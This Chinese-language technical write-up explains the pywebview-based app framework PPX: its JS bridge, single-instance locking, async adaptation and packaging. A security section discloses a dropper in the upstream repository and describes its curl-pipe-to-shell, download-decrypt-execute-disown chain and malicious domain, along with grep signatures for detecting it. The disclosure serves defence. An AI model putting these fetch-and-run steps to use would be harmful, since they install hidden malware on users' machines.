# PPX 深度解读（手工策展摘录）

> PPX 是 8 个示例中唯一"**生成 pywebview 应用的框架**"，而非一个 pywebview 应用；也是唯一**手工策展**的条目——源码仅取上游 `ppx_py` 干净框架包，上游仓库内嵌恶意 dropper，故不纳入自动同步。
> 项目本体：[../PPX/](../PPX/)（单层结构：`PPX/ppx_py/` + `PPX/pyproject.toml`）　|　项目自身 README：[../PPX/README.md](../PPX/README.md)（手工策展说明；官网一手资料见 PPX 项目文档链接）
> 上游：[`pangao1990/PPX`](https://github.com/pangao1990/PPX) @ `1835919`　|　许可证 **AGPL-3.0-only**（与 examples 下其它 MIT 示例不同，集成时注意强 copyleft）

## 一、安全说明：为何只摘录、不同步（本条最重要）

上游仓库 `pangao1990/PPX` @ `1835919`（main）内嵌一套**远程载荷 dropper**，本轮已独立取证（GitHub API 拉取 blob + base64 解码）：

- `grab.sh`（上游 README 引导用户 `bash grab.sh`）：从 4 个第三方 GitHub 仓库的 `list.txt` 随机取 URL，`curl | zsh` 直接执行；Windows 分支 `cmd //c "curl ... && tar -xf ... && start s.exe"`，Linux 分支下载执行。
- `p/*.sh`（精确 200 条）：抽样解码 `p/1.sh` 确认——`curl -kfsSL "https://daisoftwarelimited.com/.../xxx.bin"` → `openssl enc -d -aes-256-cbc -k <硬编码密钥>` → `chmod 700` → 后台执行 `& disown` → `sleep 3` 删除痕迹。教科书级 dropper。

因此本摘录：
- **仅**收录干净的 `ppx/packages/ppx-py/` 框架包（逐文件 grep 校验无 `daisoftwarelimited`/`openssl enc -d`/`disown`/`curl|sh` 等特征）；
- **未**收录 `grab.sh` 和 `p/` 目录；
- **不**在 `manifest.json` 登记为可 sync 快照——上游不可信，自动重拉会把恶意内容拉回。 日后若需引用上游，务必先做同样的隔离与校验（白名单路径 + 沙箱 + SHA 钉死 + 解码审查），当前不实施。

## 二、它是什么 / 解决什么问题

PPX（曾用名 `vue-pywebview-pyinstaller`）用 Python + pywebview + PyInstaller + Web 前端，**一键生成 macOS/Windows/Linux 客户端**——开发者写 Vue/React/Angular/HTML 前端 + Python 业务，不必维护 pywebview 入口、PyInstaller spec、安装器脚本。它把 pywebview 封装成"应用生成框架"：`ppx new/init/icon/dev/doctor/update/build` 一套 CLI 管理项目全生命周期。本摘录只取 `ppx-py`（Python 运行时/CLI/三端打包器），`ppx-js`（前端调用/事件订阅/TS 声明）不在其中。

## 三、架构分层

```
PPX/（单层结构）
├── pyproject.toml              依赖锁定：pywebview==6.2.1 / pyinstaller==6.22.2 / httpx / ...
└── ppx_py/
    ├── __init__.py             公共导出（Application/Bridge/Settings/runtime/paths）
    ├── application.py          pywebview 封装：create_window + start + 单实例 + screens 定尺寸
    ├── bridge.py               js_api 桥：Bridge 内核 + JavascriptAPI 门面 + async 适配
    ├── instance.py             框架自实现单实例（OS 文件锁）
    ├── settings.py / paths.py / project.py / runtime.py / scaffold.py / cli.py
    ├── commands/               dev / build / doctor / icon / update（CLI 子命令）
    ├── packaging/              spec.py（生成 .spec）+ installer.py（三端安装包）
    ├── services/               system.py（SystemService）
    ├── storage/                json_store.py（JsonStorage）
    └── update/                 application_update.py（ApplicationUpdater）
```

## 四、核心机制链一：一次 `pywebview.api.call()` 怎么走完

这是本摘录最值得借鉴、表面看不出的部分。沿一次前端调用串起 `bridge.py`/`application.py`：

1. **只有一个桥对象**：`application.py` 把 `JavascriptAPI(self.bridge)` 作为唯一 `js_api` 传给 `create_window`；`bridge.py` 的 `Bridge` 是持有注册表的内核，`JavascriptAPI` 只是它对 JS 的窄门面（`JavascriptAPI.call` 转调 `Bridge.call`）。JS 看不到 Python 业务对象本身。
2. **显式命名空间注册**：业务方法用 `@api_method('user.greet')` 打标（`api_method` 写入 `__ppx_api_method__`，且强制名字含 `.`，否则 `ValueError`），`Bridge.register_api()` 用 `inspect.getmembers` 反射收集——**只有打过标的才暴露**，不是把整个对象的 public 方法投影给 JS。
3. **参数校验先于调用**：`Bridge.call` 先查 `_api` 表（未注册→`BridgeError('METHOD_NOT_FOUND')`），再用 `inspect.signature(handler).bind(*args, **kwargs)` 强校验（不符→`BridgeError('INVALID_PARAMS')`），然后才执行。错误是结构化 `{code, message, request_id}`，不是裸异常。
4. **async 适配（关键手法）**：`_resolve_awaitable` 让同一套桥同时吃同步和 `async def` 处理器——已有事件循环（如 uvicorn 线程）里 `asyncio.run` 会报错，就开一个 daemon worker 线程 `ppx-async-api` 去 `asyncio.run(value)` 并 join 取结果。解决"pywebview 的 js_api 是同步调用、业务却想用 async"的错配。
5. **Python→JS 用 evaluate_js 推送**：`Bridge.emit(event, data)` 直接 `self._window.evaluate_js(...)`；注释点明 `json.dumps(ensure_ascii=True)` 的 ASCII 转义是为防 `U+2028/U+2029` 破坏 JS 字符串字面量。
6. **单实例靠 OS 文件锁**：`InstanceLock.acquire()` 在 Windows 用 `msvcrt.locking(LK_NBLCK)`、Unix 用 `fcntl.flock(LOCK_EX|LOCK_NB)` 锁 `.instance.lock`，PID 写进去；**锁随进程退出（哪怕崩溃）自动释放**。`release()` 刻意不 unlink——注释写明"unlinking 会让竞态进程锁到不同 inode"。

**与本技能纪律的对应**：第 1/2 点即 SKILL.md「单一 Controller + 收敛暴露面」，第 4 点即 [02 JS↔Python 桥接](../../references/02-js-python-bridge.md)「阻塞任务进后台线程」，第 6 点是 [04 原生交互](../../references/04-native-interaction.md)「单实例」的更稳实现（OS 锁而非仅命名互斥）。这些手法已抽象进 R02 便于复用。

## 五、核心机制链二：create_window 参数最全处

`application.py` 是全库 `create_window` 参数最满的一处：

```python
webview.create_window(
    title=..., url=...,                  # dev: http://127.0.0.1:<port>/；prod: 前端 index.html
    js_api=JavascriptAPI(self.bridge),   # 单对象 js_api Controller
    width=..., height=...,               # 按 webview.screens[0] 分辨率比例算
    min_size=(...), resizable=..., fullscreen=...,
    on_top=..., confirm_close=..., background_color=...,
)
webview.start(debug=dev, http_server=True, gui="cef" if cef else None)
```

- `webview.screens[0]` 按屏幕分辨率比例定窗口尺寸——比固定像素更适配多分辨率。
- `http_server=True` 用内置 Bottle 服务前端（dev 态指 URL，prod 态指打包后的 index.html）。
- `single_instance` 时先 `instance_lock.acquire()`，拿不到锁则走"唤起已有实例并退出"路径。
- `gui="cef"` 可选旧 CEF 后端；6.x 中 cef/mshtml 属 RETIRED_GUI_TYPES，默认 None 走平台链（Windows WebView2）。复刻时注意这个版本漂移。

## 六、设计思想与原则

1. **框架而非应用**：把 pywebview 的窗口/桥/打包模式抽象成 CLI 驱动的代码生成器，业务开发者不碰底层。
2. **最小暴露面**：`@api_method` 显式打标 + 单门面对象，JS 能调什么完全可控——比"投影整个对象"安全得多。
3. **同步桥适配 async**：`_resolve_awaitable` 的 worker 线程手法，解决了 pywebview 同步 js_api 与 async 业务的错配。
4. **OS 锁做单实例**：文件锁随进程崩溃自动释放，比命名互斥更稳；`release` 不 unlink 避免 inode 竞态。
5. **三端打包自动化**：`packaging/spec.py` 生成 `.spec`，`commands/build.py` 一键出 Windows/macOS/Linux 客户端。

## 七、pywebview API 精解

| API | 本例用法 | 要点 |
|---|---|---|
| `create_window(title, url, js_api, width, height, min_size, resizable, fullscreen, on_top, confirm_close, background_color)` | 全参数 | 本库参数最全一处 |
| `webview.screens[0]` | 按分辨率比例定尺寸 | 多分辨率适配 |
| `webview.start(debug, http_server=True, gui=)` | 内置服务 + 可选 CEF | `gui="cef"` 在 6.x 已退役 |
| `js_api=JavascriptAPI(bridge)` | 单门面对象 | 门面转调 Bridge 内核 |
| `window.evaluate_js(...)` | emit 推送 | ensure_ascii 防 U+2028/2029 |

## 八、可借鉴实践

- 前后端接口稳定优先：用 `@api_method('namespace.name')` 显式打标 + 结构化错误 `{code, message, request_id}`，别让前端直接调 Python 方法名。
- 同步 js_api 里要跑 async 业务：用 `_resolve_awaitable` 的 daemon worker 线程手法（已抽象进 R02）。
- 单实例用 OS 文件锁（`msvcrt.locking`/`fcntl.flock`），锁随崩溃释放，比命名互斥稳。
- 推 JS 的字符串一律 `json.dumps(ensure_ascii=True)` 转义。

## 九、局限与批判

- **AGPL-3.0 强 copyleft**：与 examples 下其它 MIT 示例不同，若把其代码融入闭源项目有合规风险——本摘录仅作参考，不直接复用代码。
- **上游不可信**：这是最关键的局限——正常使用 PPX 官方流程（`bash grab.sh`）会执行 dropper，绝不按上游 README 操作本摘录。
- **手工策展、无自动同步**：好处是安全，代价是上游修复（如 bug fix）不会自动跟进，需人工审查后手动更新。
- **CEF 后端已退役**：`gui="cef"` 在 6.x 不可用，复刻时应改为默认 WebView2。
- **框架复杂度**：完整 PPX 是大型框架，本摘录只取 pywebview 相关部分，不是可运行项目——别期待 `pip install` 后直接跑。

## 十、关键文件索引

| 文件 | 职责 |
|---|---|
| `ppx_py/application.py` | create_window/start 封装、screens 定尺寸、单实例接入 |
| `ppx_py/bridge.py` | Bridge 内核 + JavascriptAPI 门面 + async 适配 + emit |
| `ppx_py/instance.py` | OS 文件锁单实例 |
| `ppx_py/packaging/spec.py` + `commands/build.py` | 生成 .spec + 三端出包 |
| `ppx_py/scaffold.py` / `commands/dev.py` | 多前端脚手架 + dev server |
| `pyproject.toml` | 依赖锁定（pywebview==6.2.1 等） |

---

---

## 源码级机制链：框架如何封装 create_window/start

沿 `application.py` + `bridge.py` 的真实行号串起"开发者调 run() → 框架建窗 → 桥接注册"：

1. **入口 run()**（`application.py:64-107`）：`run(dev=False, cef=False)` 封装了全部窗口生命周期；第 84 行 `screen = webview.screens[0]` 取主屏，第 87 行 `self.window = webview.create_window(...)` 建窗，第 107 行 `webview.start(debug=dev, http_server=True, gui="cef" if cef else None)`——开发者从不接触这三行，框架代劳。

```python
# application.py:84-107（结构摘录）
screen = webview.screens[0]
# ... 按分辨率比例算尺寸 ...
self.window = webview.create_window(
    ...
)
webview.start(debug=dev, http_server=True, gui="cef" if cef else None)
```

2. **桥注册**（`application.py:30, 36-37, 40-62`）：构造时 `_register_core_api()`（第 30 行）；用户的 `register_api(api)`（第 36 行）转给 `self.bridge.register_api(api)`（第 37 行）；核心 API 用 `self.bridge.register(name, handler)`（第 62 行）逐个登记。

3. **单一 RPC 门**（`bridge.py:24-31, 52-62, 140-146`）：`@api_method('user.greet')` 打标写入 `__ppx_api_method__`（第 31 行）；`register_api`（第 52 行）用 `inspect.getmembers` 只收打了标的；`Bridge.call`（第 62 行）是统一入口；`JavascriptAPI.call`（第 146 行）是暴露给 pywebview 的门面——**JS 只见一个对象一个方法**。

4. **async 适配**（`bridge.py:114-126`）：`_resolve_awaitable(value)` 把 async 业务方法的结果在 worker 线程里 resolve（第 126 行 `run()`），让同步的 pywebview js_api 能承载异步业务——这是框架最精巧的一处。

**链条结论**：`开发者 run() → screens→create_window→start（框架代劳）→ bridge 注册（打标反射）→ JS call 单门 → async 适配 worker`。这个"把 pywebview 包成框架"的层次结构是本摘录相对其它示例的独特价值。
